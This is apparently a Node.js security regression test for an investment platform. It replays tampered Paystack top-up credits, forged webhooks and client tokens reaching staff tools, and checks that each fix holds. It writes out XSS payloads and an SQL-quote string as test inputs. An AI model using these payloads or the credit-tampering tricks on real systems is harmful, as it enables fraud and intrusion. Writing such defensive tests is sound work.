#!/usr/bin/env node
/* What the review after the attack found, held shut.
 *
 * On 13 December 2026 a script registered six clients and used the token
 * each registration returns on an API that asked only "are you signed in?".
 * check-client-table-writes replays that attack. This is the rest of the
 * platform, read for the same mistake in its other forms:
 *
 *   BELIEVING THE BROWSER ABOUT MONEY. A card top-up carries a note the
 *   browser wrote — "credit this much, to this account" — and the server
 *   credited what the note said rather than what Paystack took. R1 paid
 *   could be R49 999 credited; a negative note debited somebody else; one
 *   payment sent as "R", ["R"], [["R"]] was credited three times; verifying
 *   somebody else's reference saved THEIR card to the caller's account.
 *
 *   "SIGNED IN" TAKEN FOR "STAFF". The private-equity monitor, the course
 *   generator and the internal change requests asked for a token and
 *   nothing else — and anybody can have a token.
 *
 *   TEXT FROM OUTSIDE PRINTED ON STAFF SCREENS. The sign-up page's error
 *   log is written by people who are not even signed in, and the admin
 *   console printed it as HTML.
 *
 *   ANSWERS THAT SAY TOO MUCH. The staff sign-in lookup told anyone who
 *   typed an address which tools that person holds; the FICA status told a
 *   client what the sanctions screen said about them; the inverter
 *   diagnostics answered the whole internet.
 *
 *   TERMS AND AMOUNTS TAKEN FROM THE REQUEST. An investment's rate, term
 *   and projected return were stored as the client sent them; transfers,
 *   gifts and withdrawals took fractions of a cent; and two public
 *   endpoints would send our email, or spend our address-lookup quota, as
 *   often as anybody asked.
 *
 * Each section makes the request that used to work and then reads the
 * database, and then makes the request that is supposed to work and sees
 * that it still does.
 *
 * Requires DATABASE_URL (run-checks gives each check its own cloned database).
 *
 * Run: node server/scripts/check-review-findings.cjs
 */
'use strict';

const path   = require('path');
const fs     = require('fs');
const http   = require('http');
const crypto = require('crypto');

const ROOT = path.join(__dirname, '..', '..');

let pass = 0, fail = 0;
const ok = (name, cond, detail) => {
  if (cond) { pass++; console.log(`  ✓ ${name}`); }
  else { fail++; console.log(`  ✗ ${name}${detail ? `\n      ${detail}` : ''}`); }
};

if (!process.env.DATABASE_URL) {
  console.log('  SKIP  DATABASE_URL not set — this check needs a scratch Postgres');
  process.exit(0);
}
process.env.JWT_SECRET          = process.env.JWT_SECRET || 'check-only-not-a-real-secret';
process.env.RESEND_API_KEY      = 'check-only-not-a-real-key';
process.env.PAYSTACK_SECRET_KEY = 'check-only-not-a-real-paystack-key';
delete process.env.SESSION_BINDING;
delete process.env.FOXESS_API_KEY;
delete process.env.GEOAPIFY_API_KEY;
delete process.env.INVESTMENT_AGREEMENTS_ENABLED;

/* ── Paystack, played by this check ─────────────────────────────────────
   Whatever is in `charges` is what "Paystack" says about a reference. The
   browser's note is in metadata, exactly where the real thing echoes it. */
const charges = {};
const asked = [];
const outbox = [];
global.fetch = async (url, opts) => {
  const u = String(url);
  if (/api\.resend\.com/.test(u)) {
    try { const m = JSON.parse(opts.body); outbox.push({ to: [].concat(m.to)[0], subject: m.subject }); } catch (_) {}
    return { ok: true, status: 200, json: async () => ({ id: 're_check_' + outbox.length }), text: async () => '' };
  }
  const m = u.match(/api\.paystack\.co\/transaction\/verify\/(.+)$/);
  if (m) {
    const ref = decodeURIComponent(m[1]);
    asked.push(ref);
    const c = charges[ref];
    if (!c) return { ok: false, status: 404, json: async () => ({ status: false, message: 'Transaction reference not found' }) };
    return { ok: true, status: 200, json: async () => ({ status: true, message: 'Verification successful', data: c }) };
  }
  /* email, SMS: accepted and dropped */
  return { ok: true, status: 200, json: async () => ({ id: 'check' }), text: async () => '' };
};
const charge = (reference, cents, metadata, extra) => (charges[reference] = Object.assign({
  status: 'success', reference, amount: cents, currency: 'ZAR', metadata,
  customer: { email: 'payer@rf.example.test' },
  authorization: { reusable: true, authorization_code: 'AUTH_' + reference, card_type: 'visa', last4: '4081',
                   exp_month: '12', exp_year: '2030', bank: 'Test Bank', channel: 'card' },
}, extra || {}));

const ATK = 'RF-ATK', VIC = 'RF-VIC';

(async () => {
  const db = require(path.join(ROOT, 'server/db/pool'));
  let srv;
  const quiet = { log: console.log, warn: console.warn, error: console.error };
  const hush = () => { console.log = (...a) => { if (/^\s*(✓|✗)|passed|^\n/.test(String(a[0]))) quiet.log(...a); }; console.warn = () => {}; console.error = () => {}; };
  const loud = () => Object.assign(console, quiet);
  const section = t => { loud(); console.log('\n' + t); hush(); };
  try {
    const jwt     = require(path.join(ROOT, 'server/node_modules/jsonwebtoken'));
    const express = require(path.join(ROOT, 'server/node_modules/express'));
    const cookieParser = require(path.join(ROOT, 'server/node_modules/cookie-parser'));

    /* ═══ 0. What a charge is worth — the rule on its own ═══════════ */
    console.log('\nwhat a card payment may credit is decided by what was paid');
    const pc = require(path.join(ROOT, 'server/services/paystackCredit'));
    const c0 = (cents, meta, extra) => pc.creditFor(Object.assign({ status: 'success', reference: 'REF-1', amount: cents, currency: 'ZAR', metadata: meta }, extra || {}));
    let c = c0(10290, { wallet_credit: 100, investor_id: 'A' });
    ok('a top-up of R100 that cost R102,90 with the gateway fee credits R100',
       c.ok && c.amount === 100 && c.paid === 102.9 && c.owner === 'A' && c.capped === false, JSON.stringify(c));
    c = c0(100, { wallet_credit: 49999, investor_id: 'A' });
    ok('R1 paid with a note asking for R49 999 credits R1', c.ok && c.amount === 1 && c.capped === true && c.asked === 49999, JSON.stringify(c));
    c = c0(100, { wallet_credit: -40000, investor_id: 'B' });
    ok('  and a note asking for MINUS R40 000 credits R1 — never a debit', c.ok && c.amount === 1 && c.capped === true, JSON.stringify(c));
    c = c0(100, { wallet_credit: '1e9' });
    ok('  whatever way the number is spelt', c.ok && c.amount === 1, JSON.stringify(c));
    c = c0(100, { wallet_credit: 1.00 });
    ok('a note asking for exactly what was paid is honoured, and is not reported as capped', c.ok && c.amount === 1 && c.capped === false, JSON.stringify(c));
    c = c0(5000, {});
    ok('no note at all: what was paid, and nobody named', c.ok && c.amount === 50 && c.owner === null && c.capped === false, JSON.stringify(c));
    c = c0(5000, { investor_id: 'A', sub_account_id: 'S1' });
    ok('the sub-account the payment named is carried', c.ok && c.subAccountId === 'S1', JSON.stringify(c));
    ok('a payment of nothing is not a credit', !c0(0, { wallet_credit: 10 }).ok && !c0(-500, {}).ok && !c0('abc', {}).ok);
    ok('nor is one in another currency', !c0(100000, { wallet_credit: 1000 }, { currency: 'USD' }).ok && c0(100, {}, { currency: 'zar' }).ok);
    ok('nor one that did not succeed', !c0(5000, {}, { status: 'abandoned' }).ok && !c0(5000, {}, { status: 'failed' }).ok);
    ok('nor one whose reference is not a plain string',
       !c0(5000, {}, { reference: ['REF-1'] }).ok && !c0(5000, {}, { reference: { a: 1 } }).ok && !c0(5000, {}, { reference: '' }).ok);
    ok('a reference is letters, digits and the punctuation Paystack uses',
       pc.isReference('SVC-PS-1797142294000') && pc.isReference('ATU-20261213-SVC-02C4OT') && pc.isReference('SAP-123')
       && !pc.isReference(['SVC-PS-1']) && !pc.isReference('a b') && !pc.isReference("x';--") && !pc.isReference('abc') && !pc.isReference(null));
    ok('money is rounded to the cent', pc.round2(1.005) === 1.01 || pc.round2(1.005) === 1 ? pc.round2(10.129) === 10.13 && pc.round2('x') === 0 : false);

    /* ── The book ───────────────────────────────────────────────────── */
    hush();
    await db.query(`DELETE FROM paystack_authorizations WHERE investor_id LIKE 'RF-%'`);
    await db.query(`DELETE FROM international_waitlist WHERE email LIKE '%@rf.example.test'`);
    await db.query(`DELETE FROM sub_accounts WHERE parent_investor_id LIKE 'RF-%'`);
    await db.query(`DELETE FROM investment_pools WHERE id LIKE 'RF-POOL-%'`);
    for (const t of ['transactions', 'testimonials', 'fica_checks', 'support_tickets', 'investments']) {
      await db.query(`DELETE FROM ${t} WHERE investor_id LIKE 'RF-%'`);
    }
    await db.query(`DELETE FROM invest_funnel_events WHERE investor_id LIKE 'RF-%'`);
    await db.query(`DELETE FROM signup_friction_events WHERE session_id LIKE 'rfcheck%'`);
    await db.query(`DELETE FROM change_requests WHERE employee_id LIKE 'EMP-RF-%'`);
    await db.query(`DELETE FROM users WHERE email LIKE '%@rf.example.test'`);
    await db.query(`DELETE FROM investors WHERE id LIKE 'RF-%'`);
    await db.query(`DELETE FROM employees WHERE id LIKE 'EMP-RF-%'`);

    for (const [id, first] of [[ATK, 'New'], [VIC, 'Real']]) {
      await db.query(
        `INSERT INTO investors (id, first_name, last_name, email, status, wallet_balance, fica_status, kyc_status, fica_manual_reason, last_sanctions_check)
         VALUES ($1,$2,'Client',$3,'active',1000,'approved','approved','Possible sanctions match: review',NOW())`,
        [id, first, `${id.toLowerCase()}@rf.example.test`]);
    }
    const user = async id => (await db.query(
      `INSERT INTO users (email, password_hash, role, first_name, last_name, is_active, investor_id)
       VALUES ($1,'x','investor','U','Ser',true,$2) RETURNING id`, [`${id.toLowerCase()}@rf.example.test`, id])).rows[0].id;
    const atkUser = await user(ATK), vicUser = await user(VIC);
    for (const [id, title, level, apps] of [['EMP-RF-JNR', 'Analyst', 'junior', ['employee']],
                                            ['EMP-RF-PE',  'Analyst', 'junior', ['employee', 'pe_monitor']],
                                            ['EMP-RF-LEAD', 'Team Lead', 'lead', ['employee']]]) {
      await db.query(
        `INSERT INTO employees (id, first_name, last_name, email, role, level, department, status, pin_set, app_access, xp_points)
         VALUES ($1,'Check','Staff',$2,$3,$4,'Operations','active',true,$5::TEXT[],120)`,
        [id, `${id.toLowerCase()}@rf.example.test`, title, level, apps]);
    }
    /* People with NO allocation of their own — everybody added since the
       first one was made — get what their job title is given. */
    for (const [id, title, level, status] of [['EMP-RF-NA',  'Investment Analyst', 'mid', 'active'],
                                              ['EMP-RF-NM',  'Marketing', 'mid', 'active'],
                                              ['EMP-RF-NX',  'Marketing', 'executive', 'active'],
                                              ['EMP-RF-GONE', 'Investment Analyst', 'mid', 'inactive']]) {
      await db.query(
        `INSERT INTO employees (id, first_name, last_name, email, role, level, department, status, pin_set, app_access)
         VALUES ($1,'Check','Staff',$2,$3,$4,'Operations',$5,true,NULL)`,
        [id, `${id.toLowerCase()}@rf.example.test`, title, level, status]);
    }
    const savedMatrix = (await db.query(`SELECT value FROM platform_settings WHERE key = 'rbac_matrix'`)).rows[0];
    await db.query(`DELETE FROM platform_settings WHERE key = 'rbac_matrix'`);
    await db.query(`INSERT INTO fica_checks (id, investor_id, trigger, overall_status, sanctions_check_status)
                    VALUES ('RF-FC1', $1, 'signup', 'manual_review', 'match')`, [ATK]);

    const sign = p => jwt.sign(p, process.env.JWT_SECRET, { expiresIn: '1h' });
    const emp = (id, role, level, apps) => sign({ id, empId: id, role, level, apps, email: `${id.toLowerCase()}@rf.example.test`, firstName: 'Check', lastName: 'Staff' });
    const T = {
      atk:  sign({ id: atkUser, role: 'investor', email: 'rf-atk@rf.example.test', investorId: ATK }),
      vic:  sign({ id: vicUser, role: 'investor', email: 'rf-vic@rf.example.test', investorId: VIC }),
      jnr:  emp('EMP-RF-JNR', 'staff', 'junior', ['employee']),
      pe:   emp('EMP-RF-PE', 'staff', 'junior', ['employee', 'pe_monitor']),
      lead: emp('EMP-RF-LEAD', 'staff', 'lead', ['employee']),
      director: emp('EMP-RF-LEAD', 'director', 'executive', ['employee']),
      /* An admin who came in through the main login: a role and no app list. */
      admin: sign({ id: 'rf-admin', role: 'admin', email: 'admin@rf.example.test' }),
    };

    const ROUTERS = {
      '/api/payments':        'payments',
      '/api/pe':              ['pe-extract', 'pe-insights'],
      '/api/pe/documents':    'pe-documents',
      '/api/ai':              'aiCourses',
      '/api/change-requests': 'changeRequests',
      '/api/analytics':       'friction',
      '/api/testimonials':    'testimonials',
      '/api/products':        'products',
      '/api/fica':            'fica',
      '/api/auth':            'auth',
      '/api/tables':          'tables',
      '/api/gifts':           'gifts',
      '/api/withdrawals':     'withdrawals',
      '/api/waitlist':        'waitlist',
      '/api/address':         'address',
    };
    const app = express();
    /* The raw body, kept the way server/index.js keeps it: the webhook's
       signature is over the bytes, not over the parsed object. */
    app.use(express.json({ limit: '2mb', verify: (req, _res, buf) => { req.rawBody = buf; } }));
    app.use(cookieParser());
    const mounted = {};
    for (const [mount, names] of Object.entries(ROUTERS)) {
      for (const n of [].concat(names)) {
        const r = require(path.join(ROOT, 'server/routes', n + '.js'));
        app.use(mount, r);
        mounted[n] = { mount, router: r };
      }
    }
    srv = await new Promise(r => { const x = app.listen(0, '127.0.0.1', () => r(x)); });
    const call = (method, p, token, payload, headers) => new Promise(res => {
      const data = payload === undefined ? null : Buffer.from(typeof payload === 'string' ? payload : JSON.stringify(payload));
      const h = Object.assign({}, headers || {});
      if (token) h.Authorization = `Bearer ${token}`;
      if (data) { h['Content-Type'] = 'application/json'; h['Content-Length'] = data.length; }
      const q = http.request({ host: '127.0.0.1', port: srv.address().port, path: p, method, headers: h }, x => {
        let s = ''; x.on('data', d => s += d);
        x.on('end', () => { let b = {}; try { b = JSON.parse(s || '{}'); } catch (_) { b = { raw: s }; } res({ status: x.statusCode, body: b }); });
      });
      q.on('error', e => res({ status: 0, body: { error: e.message } }));
      if (data) q.write(data); q.end();
    });
    const one = async (sql, args) => (await db.query(sql, args)).rows[0];
    const wallet = async id => Number((await one('SELECT wallet_balance FROM investors WHERE id = $1', [id])).wallet_balance);
    /* The card on file for an account: the code of the payment it came from. */
    const cardOf = async id => ((await one('SELECT authorization_code FROM paystack_authorizations WHERE investor_id = $1', [id])) || {}).authorization_code || null;
    const ledger = async ref => (await db.query('SELECT investor_id, amount::float AS amount, status, reference FROM transactions WHERE reference = $1', [ref])).rows;
    const settle = (ms) => new Promise(r => setTimeout(r, ms || 250));
    /* Every route a router declares, with its parameters filled in. */
    const routesOf = name => {
      const { mount, router } = mounted[name];
      const out = [];
      for (const layer of router.stack) {
        if (!layer.route) continue;
        for (const m of Object.keys(layer.route.methods)) {
          out.push({ method: m.toUpperCase(), path: mount + String(layer.route.path).replace(/:[A-Za-z_]+/g, 'x1') });
        }
      }
      return out;
    };

    /* ═══ 1. The browser's return from Paystack ═════════════════════ */
    section('a card top-up credits what Paystack took, to whoever paid');
    let before = await wallet(ATK);
    charge('RF-PAY-1', 100, { investor_id: ATK, wallet_credit: 49999 });
    let r2x;
    let r = await call('POST', '/api/payments/paystack/verify', T.atk, { reference: 'RF-PAY-1' });
    let rows = await ledger('RF-PAY-1');
    ok('R1 paid with a note saying R49 999: the wallet rises by R1',
       r.status === 200 && (await wallet(ATK)) === before + 1, `HTTP ${r.status} ${JSON.stringify(r.body)} wallet ${before} → ${await wallet(ATK)}`);
    ok('  and the ledger says R1', rows.length === 1 && rows[0].amount === 1 && rows[0].investor_id === ATK, JSON.stringify(rows));
    ok('  the card they paid with is saved for them — it is their card', r.body.authSaved === true && (await cardOf(ATK)) === 'AUTH_RF-PAY-1', String(await cardOf(ATK)));

    before = await wallet(ATK);
    r = await call('POST', '/api/payments/paystack/verify', T.atk, { reference: 'RF-PAY-1' });
    ok('the same reference again credits nothing', r.status === 200 && r.body.alreadyProcessed === true && (await wallet(ATK)) === before,
       `HTTP ${r.status} ${JSON.stringify(r.body)}`);

    const askedBefore = asked.length;
    const shapes = [['RF-PAY-1'], [['RF-PAY-1']], { reference: 'RF-PAY-1' }, 12345678, 'RF PAY 1', '', null];
    const wrong = [];
    for (const s of shapes) {
      const x = await call('POST', '/api/payments/paystack/verify', T.atk, { reference: s });
      if (x.status !== 400) wrong.push(`${JSON.stringify(s)} → ${x.status}`);
    }
    ok('a reference that is not a plain string is refused — ["R"] was a second credit for one payment', wrong.length === 0, wrong.join(', '));
    ok('  before Paystack is even asked', asked.length === askedBefore, `${asked.length - askedBefore} lookups`);
    ok('  and the wallet has not moved', (await wallet(ATK)) === before && (await db.query(`SELECT 1 FROM transactions WHERE investor_id = $1`, [ATK])).rowCount === 1);

    before = await wallet(ATK);
    charge('RF-PAY-NEG', 100, { investor_id: ATK, wallet_credit: -40000 });
    r = await call('POST', '/api/payments/paystack/verify', T.atk, { reference: 'RF-PAY-NEG' });
    ok('a note asking for a negative credit credits what was paid', r.status === 200 && (await wallet(ATK)) === before + 1, `HTTP ${r.status} wallet ${before} → ${await wallet(ATK)}`);

    /* The real client's own payment, with their card behind it. */
    charge('ATU-20261213-RF-VIC', 20580, { investor_id: VIC, wallet_credit: 200, source: 'auto_topup' });
    before = await wallet(ATK);
    const vicBefore = await wallet(VIC);
    r = await call('POST', '/api/payments/paystack/verify', T.atk, { reference: 'ATU-20261213-RF-VIC' });
    ok('asking to verify a payment made for another account is refused', r.status === 403, `HTTP ${r.status} ${JSON.stringify(r.body)}`);
    ok('  nothing is credited to the caller', (await wallet(ATK)) === before && (await ledger('ATU-20261213-RF-VIC')).length === 0);
    ok('  and the other client\'s card is not saved against them',
       (await cardOf(ATK)) !== 'AUTH_ATU-20261213-RF-VIC', String(await cardOf(ATK)));
    /* The same, once the payment is on the ledger — which is the state the
       monthly references are in, and the path that used to hand the card over. */
    r = await call('POST', '/api/payments/paystack/verify', T.vic, { reference: 'ATU-20261213-RF-VIC' });
    const vicCard = await one('SELECT authorization_code, last4 FROM paystack_authorizations WHERE investor_id = $1', [VIC]);
    ok('the client who made it is credited what they asked for, less nothing more than the fee',
       r.status === 200 && (await wallet(VIC)) === vicBefore + 200, `HTTP ${r.status} ${JSON.stringify(r.body)} wallet ${vicBefore} → ${await wallet(VIC)}`);
    ok('  and their card is saved for THEM', r.body.authSaved === true && !!vicCard && vicCard.authorization_code === 'AUTH_ATU-20261213-RF-VIC', JSON.stringify(vicCard));
    r = await call('POST', '/api/payments/paystack/verify', T.atk, { reference: 'ATU-20261213-RF-VIC' });
    ok('once it is on the ledger, the other account is still refused', r.status === 403 && r.body.authSaved === undefined, `HTTP ${r.status} ${JSON.stringify(r.body)}`);
    ok('  and still does not hold their card', (await cardOf(ATK)) !== 'AUTH_ATU-20261213-RF-VIC' && (await cardOf(VIC)) === 'AUTH_ATU-20261213-RF-VIC', String(await cardOf(ATK)));

    /* A payment that names nobody. Refusing it would strand money a client
       has paid, so it is credited — and that is all. */
    charge('RF-PAY-ANON', 5000, {});
    before = await wallet(ATK);
    r = await call('POST', '/api/payments/paystack/verify', T.atk, { reference: 'RF-PAY-ANON' });
    ok('a payment whose note names nobody is credited to whoever returns with it', r.status === 200 && (await wallet(ATK)) === before + 50, `HTTP ${r.status} ${JSON.stringify(r.body)}`);
    ok('  but no card is saved from it', r.body.authSaved === false && (await cardOf(ATK)) !== 'AUTH_RF-PAY-ANON', `${JSON.stringify(r.body)} ${await cardOf(ATK)}`);

    /* Paystack's own spelling of the reference is the one that is recorded. */
    charges['rf-pay-case'] = charge('RF-PAY-CASE', 3000, { investor_id: ATK, wallet_credit: 30 });
    before = await wallet(ATK);
    r = await call('POST', '/api/payments/paystack/verify', T.atk, { reference: 'rf-pay-case' });
    const r2 = await call('POST', '/api/payments/paystack/verify', T.atk, { reference: 'RF-PAY-CASE' });
    ok('one payment asked about under two spellings is credited once, under Paystack\'s reference',
       r.status === 200 && r2.status === 200 && r2.body.alreadyProcessed === true && (await wallet(ATK)) === before + 30
       && (await ledger('RF-PAY-CASE')).length === 1 && (await ledger('rf-pay-case')).length === 0,
       `${r.status}/${r2.status} ${JSON.stringify(r2.body)} wallet ${before} → ${await wallet(ATK)}`);

    charge('RF-PAY-USD', 100000, { investor_id: ATK, wallet_credit: 1000 }, { currency: 'USD' });
    charge('RF-PAY-FAIL', 100000, { investor_id: ATK, wallet_credit: 1000 }, { status: 'abandoned' });
    before = await wallet(ATK);
    r = await call('POST', '/api/payments/paystack/verify', T.atk, { reference: 'RF-PAY-USD' });
    const r3 = await call('POST', '/api/payments/paystack/verify', T.atk, { reference: 'RF-PAY-FAIL' });
    const r4 = await call('POST', '/api/payments/paystack/verify', T.atk, { reference: 'RF-PAY-NONE' });
    ok('a payment in another currency, an abandoned one and one Paystack has never heard of credit nothing',
       r.status === 400 && r3.status === 400 && r4.status === 400 && (await wallet(ATK)) === before, `${r.status}/${r3.status}/${r4.status}`);
    r = await call('POST', '/api/payments/paystack/verify', null, { reference: 'RF-PAY-1' });
    ok('and nobody verifies anything without signing in', r.status === 401, `HTTP ${r.status}`);

    /* ═══ 2. Paystack's own message ═════════════════════════════════ */
    section('the webhook is signed by Paystack, and its note is still only a note');
    const hook = (event, data, sig) => {
      const raw = JSON.stringify({ event, data });
      const s = sig || crypto.createHmac('sha512', process.env.PAYSTACK_SECRET_KEY).update(raw).digest('hex');
      return call('POST', '/api/payments/paystack/webhook', null, raw, { 'x-paystack-signature': s });
    };
    let vb = await wallet(VIC);
    r = await hook('charge.success', { status: 'success', reference: 'RF-HOOK-NEG', amount: 100, currency: 'ZAR', metadata: { investor_id: VIC, wallet_credit: -40000 } });
    await settle(500);
    ok('R1 paid, naming another client and MINUS R40 000: they gain R1 and lose nothing',
       r.status === 200 && (await wallet(VIC)) === vb + 1, `HTTP ${r.status} wallet ${vb} → ${await wallet(VIC)}`);
    vb = await wallet(ATK);
    r = await hook('charge.success', { status: 'success', reference: 'RF-HOOK-BIG', amount: 100, currency: 'ZAR', metadata: { investor_id: ATK, wallet_credit: 49999 } });
    await settle(500);
    ok('R1 paid with a note saying R49 999: R1', r.status === 200 && (await wallet(ATK)) === vb + 1 && ((await ledger('RF-HOOK-BIG'))[0] || {}).amount === 1,
       `wallet ${vb} → ${await wallet(ATK)} ${JSON.stringify(await ledger('RF-HOOK-BIG'))}`);
    vb = await wallet(ATK);
    r = await hook('charge.success', { status: 'success', reference: 'RF-HOOK-BIG', amount: 100, currency: 'ZAR', metadata: { investor_id: ATK, wallet_credit: 1 } });
    await settle(400);
    ok('the same message delivered twice credits once', (await wallet(ATK)) === vb && (await ledger('RF-HOOK-BIG')).length === 1);
    r = await hook('charge.success', { status: 'success', reference: ['RF-HOOK-ARR'], amount: 100000, currency: 'ZAR', metadata: { investor_id: ATK } });
    const r5 = await hook('charge.success', { status: 'success', reference: 'RF-HOOK-ZERO', amount: 0, currency: 'ZAR', metadata: { investor_id: ATK, wallet_credit: 5000 } });
    const r6 = await hook('charge.success', { status: 'success', reference: 'RF-HOOK-USD', amount: 100000, currency: 'USD', metadata: { investor_id: ATK } });
    await settle(500);
    ok('a reference that is not a string, a payment of nothing and one in dollars credit nothing',
       (await wallet(ATK)) === vb && (await ledger('RF-HOOK-ZERO')).length === 0 && (await ledger('RF-HOOK-USD')).length === 0,
       `${r.status}/${r5.status}/${r6.status} wallet ${vb} → ${await wallet(ATK)}`);
    r = await hook('charge.success', { status: 'success', reference: 'RF-HOOK-FORGED', amount: 500000, currency: 'ZAR', metadata: { investor_id: ATK } }, 'ab'.repeat(64));
    await settle(300);
    ok('a message Paystack did not sign is refused outright', r.status === 400 && (await wallet(ATK)) === vb && (await ledger('RF-HOOK-FORGED')).length === 0, `HTTP ${r.status}`);
    vb = await wallet(VIC);
    r = await hook('charge.success', { status: 'success', reference: 'RF-HOOK-OK', amount: 51450, currency: 'ZAR', metadata: { investor_id: VIC, wallet_credit: 500, gateway_fee: 14.5 } });
    await settle(500);
    ok('and an honest top-up of R500 still arrives as R500', r.status === 200 && (await wallet(VIC)) === vb + 500, `wallet ${vb} → ${await wallet(VIC)}`);

    /* ═══ 3. The last line before the wallet, and the monthly charge ═ */
    section('nothing reaches a wallet as a credit unless it is one');
    const paySrc = fs.readFileSync(path.join(ROOT, 'server/routes/payments.js'), 'utf8');
    const creditFn = paySrc.slice(paySrc.indexOf('async function creditWallet('), paySrc.indexOf("router.post('/paystack/verify'"));
    ok('creditWallet itself refuses an amount that is not positive, before it opens a transaction',
       /if \(!Number\.isFinite\(amount\) \|\| !\(amount > 0\)\)\s*\{\s*throw/.test(creditFn)
       && creditFn.indexOf('!(amount > 0)') < creditFn.indexOf('pool.connect()'), 'the guard at the top of creditWallet');
    ok('  and a reference that is not a plain string', /if \(!paystackCredit\.isReference\(reference\)\)\s*\{\s*throw/.test(creditFn)
       && creditFn.indexOf('isReference(reference)') < creditFn.indexOf('pool.connect()'));
    ok('neither Paystack path reads the credit from the note any more',
       !/Number\(\s*(psData\.data\??\.)?metadata\??\.wallet_credit/.test(paySrc) && !/metadata\??\.wallet_credit\s*\)?\s*\|\|/.test(paySrc)
       && (paySrc.match(/paystackCredit\.creditFor\(/g) || []).length === 2, 'both the verify route and the webhook go through creditFor');
    const autopay = fs.readFileSync(path.join(ROOT, 'server/services/stokvelAutopay.js'), 'utf8');
    const ap = autopay.slice(autopay.indexOf('const written = await recordTransaction('), autopay.indexOf("await client.query('COMMIT');", autopay.indexOf('const written = await recordTransaction(')));
    ok('the monthly stokvel charge credits the wallet only when it wrote the ledger row — the webhook reports the same charge',
       /if \(written\) \{\s*await client\.query\(\s*'UPDATE investors SET wallet_balance = wallet_balance \+ \$1/.test(ap)
       && (ap.match(/UPDATE investors SET wallet_balance/g) || []).length === 1, ap.slice(-300));

    /* ═══ 4. Signed in is not staff ═════════════════════════════════ */
    section('a client\'s token opens none of the staff tools');
    const refusedFor = async (names, token, want) => {
      const bad = [];
      let n = 0;
      for (const name of [].concat(names)) {
        for (const rt of routesOf(name)) {
          n++;
          const x = await call(rt.method, rt.path, token, rt.method === 'GET' || rt.method === 'DELETE' ? undefined : {});
          if (x.status !== want) bad.push(`${rt.method} ${rt.path} → ${x.status}`);
        }
      }
      return { bad, n };
    };
    const PE = ['pe-extract', 'pe-insights', 'pe-documents'];
    let q = await refusedFor(PE, T.atk, 403);
    ok(`every private-equity monitor route refuses a client (${q.n} routes)`, q.n >= 14 && q.bad.length === 0, q.bad.join(', '));
    q = await refusedFor(PE, null, 401);
    ok('  and anybody not signed in', q.bad.length === 0, q.bad.join(', '));
    q = await refusedFor(PE, T.jnr, 403);
    ok('  and a member of staff who has not been granted the tool', q.bad.length === 0, q.bad.join(', '));
    const PE_READS = ['/api/pe/afs-due', '/api/pe/documents/list?company_id=x1'];
    const reach = async (tok) => { const out = []; for (const p of PE_READS) out.push((await call('GET', p, tok)).status); return out.join('/'); };
    const open = [];
    for (const [who, tok] of [['granted staff', T.pe], ['a director', T.director], ['an admin from the main login', T.admin]]) {
      const got = await reach(tok);
      if (got !== '200/200') open.push(`${who}: ${got}`);
    }
    ok('staff granted it, a director and an admin still get in', open.length === 0, open.join(', '));

    /* Decided from the staff record, the way the staff pages decide which
       tiles to show — not from the list in the token, which says
       ['employee'] for anybody who has never been given an allocation. */
    const tok = (id, apps) => emp(id, 'staff', 'mid', apps);
    let got = await reach(tok('EMP-RF-NA', ['employee']));
    ok('an analyst with no allocation of their own has the tool their job title gives them', got === '200/200', got);
    got = await reach(tok('EMP-RF-NM', ['employee']));
    ok('  somebody in marketing with none does not', got === '403/403', got);
    got = await reach(tok('EMP-RF-NX', ['employee']));
    ok('  an executive with none has every tool', got === '200/200', got);
    await db.query(`INSERT INTO platform_settings (key, value, description, updated_at) VALUES ('rbac_matrix', $1, 'check', NOW())`,
      [JSON.stringify({ 'Marketing': ['employee', 'pe_monitor'], 'Investment Analyst': ['employee'] })]);
    got = await reach(tok('EMP-RF-NM', ['employee'])) + ' ' + await reach(tok('EMP-RF-NA', ['employee']));
    ok('  and the Director Panel\'s matrix, once somebody has saved one, is the one that counts', got === '200/200 403/403', got);
    await db.query(`DELETE FROM platform_settings WHERE key = 'rbac_matrix'`);
    got = await reach(tok('EMP-RF-JNR', ['employee', 'pe_monitor']));
    ok('a token that still lists a tool since taken away opens nothing', got === '403/403', got);
    await db.query(`UPDATE employees SET app_access = ARRAY[]::TEXT[] WHERE id = 'EMP-RF-NA'`);
    got = await reach(tok('EMP-RF-NA', ['employee']));
    ok('an allocation of nothing is nothing — it does not fall back to the job title', got === '403/403', got);
    got = await reach(tok('EMP-RF-GONE', ['employee', 'pe_monitor']));
    ok('and somebody who has left is not signed in at all, whatever their token says', got === '401/401', got);
    got = await reach(emp('EMP-RF-NOBODY', 'staff', 'mid', ['employee', 'pe_monitor']));
    ok('  nor is a token for a staff record that does not exist', got === '401/401', got);
    got = await reach(sign({ id: 'rf-ifa', role: 'ifa', ifaId: 'IFA-RF', email: 'adviser@rf.example.test' }))
        + ' ' + await reach(sign({ id: 'rf-fm', role: 'fund_manager', email: 'fm@rf.example.test' }));
    ok('  nor an adviser, or anybody else from the main login who is not an admin or a director', got === '403/403 403/403', got);
    if (savedMatrix) await db.query(`INSERT INTO platform_settings (key, value, description, updated_at) VALUES ('rbac_matrix', $1, 'Role-based access control matrix', NOW())`, [savedMatrix.value]);

    const AI = [['POST', '/api/ai/generate-course'], ['GET', '/api/ai/course-jobs'], ['GET', '/api/ai/course-jobs/x1'],
                ['POST', '/api/ai/generate-quiz/x1'], ['POST', '/api/ai/backfill-quizzes']];
    const aiBad = [];
    for (const [m, p] of AI) {
      const x = await call(m, p, T.atk, m === 'POST' ? {} : undefined);
      if (x.status !== 403) aiBad.push(`${m} ${p} → ${x.status}`);
    }
    ok('a client cannot start an AI course or quiz generation, or read the jobs', aiBad.length === 0, aiBad.join(', '));
    r = await call('GET', '/api/ai/course-jobs', T.jnr);
    ok('  staff still can', r.status !== 403 && r.status !== 401, `HTTP ${r.status}`);

    q = await refusedFor('changeRequests', T.atk, 403);
    ok(`every internal change-request route refuses a client (${q.n} routes)`, q.n >= 9 && q.bad.length === 0, q.bad.join(', '));
    r = await call('POST', '/api/change-requests', T.jnr, { title: 'A printer for the second floor', description: 'The first floor one is always busy.',
                                                           priority: '"><img src=x onerror=alert(1)>', category: 'x" onmouseover="alert(1)' });
    const crId = r.body.data && r.body.data.id;
    ok('staff still raise one', r.status === 201 && !!crId, `HTTP ${r.status} ${JSON.stringify(r.body).slice(0, 200)}`);
    ok('  and a priority or category that is not one of the labels is stored as the default',
       !!crId && r.body.data.priority === 'medium' && r.body.data.category === 'other', JSON.stringify(r.body.data || {}).slice(0, 200));
    r = await call('GET', '/api/change-requests', T.jnr);
    ok('  and read the list', r.status === 200 && (r.body.data || []).some(x => x.id === crId), `HTTP ${r.status}`);
